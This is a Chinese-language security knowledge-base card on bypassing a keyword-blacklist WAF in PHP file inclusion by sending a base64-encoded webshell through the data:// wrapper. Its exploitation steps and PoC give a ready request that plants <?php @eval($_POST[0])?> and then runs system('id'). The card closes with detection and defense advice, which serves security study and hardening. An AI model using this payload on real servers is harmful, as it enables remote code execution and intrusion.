---
id: web-php-file-inclusion-data-base64-keyword-waf-bypass
title: LFI 关键字黑名单绕过：data:// 加 base64 编码 PHP 载荷，include 参数不含可疑子串仍被解码执行
type: scenario
domain: web
path: web/php/file-inclusion
technique: lfi-data-wrapper-base64-waf-bypass
tags:
- web
- php
- file-inclusion
- lfi
- data-wrapper
- base64
- waf-bypass
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1127
  verified_at: '2026-12-13T07:13:22+08:00'
  notes: 已对照原文全文及3张截图核对，data:text/plain;base64载荷解码为<?php @eval($_POST[0])?>无=填充，WAF关键字与allow_url_include前提一致，无比赛名
url: /docs/web/php/file-inclusion/web-php-file-inclusion-data-base64-keyword-waf-bypass/
draft: false
kb_aliases:
- data:// base64 绕 WAF
- 文件包含关键字黑名单绕过
- base64 包裹 PHP 载荷 include
- allow_url_include data base64
- LFI 关键字过滤绕过
---

## 一句话结论

当 `include $_GET['me']` 前有一个关键字黑名单（拦截 `<`、`?`、`php`、`eval`、`system`、`file`、`flag`、`=`、`%`、`` ` `` 等子串），而 `allow_url_include=On` 时，把最小 PHP 载荷整体 base64 编码，拼成 `data:text/plain;base64,<b64>` 传入：include 参数里只出现 data 协议和 base64 字母，黑名单关键字全部藏在编码后的内容里，PHP 解码后照常当作 PHP 执行，即可获得命令/代码执行。

## 原理

- **data 包装器的解码语义**：`data:text/plain;base64,<data>` 由 PHP 流包装器解码，`include` 拿到的是 base64 解码后的原始字节；若字节内容是 `<?php ... ?>`，PHP 会把它作为代码解析执行。
- **为什么能绕关键字黑名单**：WAF 只对原始参数值做 `preg_match`。`<?php @eval($_POST[0])?>` 的 base64 形式是纯 `[A-Za-z0-9+/]` 字符串，不含 `<`、`?`、`php`、`eval`、`flag` 等任何被禁子串；同时该载荷 24 字节恰好被 3 整除，base64 无 `=` 填充，连 `=` 黑名单也一并躲过。
- **传输编码与黑名单的关系**：base64 里若出现 `+`，在 URL 中需写成 `%2B`；但 WAF 检查的是 URL 解码后的参数值（此时又是 `+`，而非 `%`），所以 `%` 黑名单不生效。同理只保留一个 `me` 参数即可避开 `&`。实践中也可挑选 base64 不含 `+` 的等价 PHP 代码。
- **前提**：`allow_url_include=On`（默认 Off，需从 phpinfo/配置确认）；data 包装器未被 `disable_functions`/`allow_url_fopen` 相关配置禁用；include 参数完全可控。
- **与短标签卡的关系**：`data:,<?=...` 直出代码适合没有 WAF 的场景；本卡解决的是"原文里连 `<?`、`php` 都被过滤"时的编码绕过，两者是同一原语的不同触发条件。

## 触发条件

- 文件包含入口可控（`include/require $_GET[...]`），且 `allow_url_include=On`。
- WAF 对参数做关键字/符号黑名单（本例拦 `< ? php echo filter flag system file % & = \` eval`），但不解码后检测、不拦 `data` 协议。
- 被 include 的代码需要可执行 PHP 标签；base64 解码后的载荷含 `<?php` 或 `<?=`。

## 利用步骤

1. 访问 `?phpinfo=1`（或已知配置）确认 `allow_url_fopen`、`allow_url_include` 均开启；关闭时改用日志包含/`php://filter` 链等其它路径。
2. 构造最小 PHP 载荷（如 `<?php @eval($_POST[0])?>`），整体 base64 编码；去掉或确认无 `=` 填充（长度不是 3 的倍数时可裁剪载荷或调整代码）。
3. 拼 URL：`?iknow=1&me=data:text/plain;base64,<b64>`；base64 中 `+` 用 `%2B` 传输。
4. 服务端 include 该 data URL，载荷被执行；随后向同一地址 POST `0=<命令>` 通过 `@eval($_POST[0])` 执行任意代码/命令。
5. 若目标同时拦截 `data` 关键字，可换 `php://filter/convert.base64-decode/resource=...` 或其它包装器，但要注意 `filter` 同样可能被黑名单命中。

## PoC

原文载荷（`<?php @eval($_POST[0])?>` 的 base64）：

```http
GET /?iknow=1&me=data:text/plain;base64,PD9waHAgQGV2YWwoJF9QT1NUWzBdKT8%2B HTTP/1.1
Host: target
```

`PD9waHAgQGV2YWwoJF9QT1NUWzBdKT8+` 解码即 `<?php @eval($_POST[0])?>`（无 `=` 填充，`+` 以 `%2B` 传输）。之后 POST `0=system('id');` 即执行命令。

## 变体与关联

- 变体：base64 换成 `data://text/plain,` 后 URL 编码的明文 PHP（无 `<`/`?` 黑名单时）；或 `data:text/plain;base64` 换成其它支持的 mediatype，效果相同。
- 变体：WAF 拦 `data` 时改用 `php://filter/convert.base64-decode/resource=` 指向可控文件，或日志/会话文件包含；若 `allow_url_include=Off`，`data://` 不可用，只能走本地文件路径类包含。
- 关联 [[web-php-file-inclusion-data-wrapper-short-tag-rce]]：data 包装器 + 短标签的通用 LFI RCE 原语；本卡补充"关键字黑名单 + base64 编码"的触发条件与 PoC。
- 关联 [[ctf-web-php-weak-compare-php-filter-data-wrapper]]：data:// base64 用于满足内容/弱比较校验；本卡用于绕 include 关键字黑名单。
- 关联 [[web-php-file-inclusion-filter-name-partial-urlencode-bypass]]：另一类通过编码/部分 URL 编码绕过 filter 关键字限制的做法。
- 边界：WAF 若先解码再匹配、或专门检测 base64 长串并解码扫描，本手法失效；`allow_url_include=Off` 时整个 data 路线不可用。

## 检测与防御

- 防御：关闭 `allow_url_include`（以及不需要时的 `allow_url_fopen`）；include 路径使用白名单/固定前缀，禁止 URL 包装器；对参数先解码后统一做内容检测。
- 检测：请求参数出现 `data:text/plain;base64,`、`data:application/`、`php://filter` 等包装器；参数值是大段纯 base64 且无路径特征；include 后紧跟 POST 参数触发的命令执行行为。
- 代码审计特征：`include/require` 直接拼接 `$_GET/$_POST` 变量且与 WAF 黑名单分离实现，是典型的高危 LFI 模式。
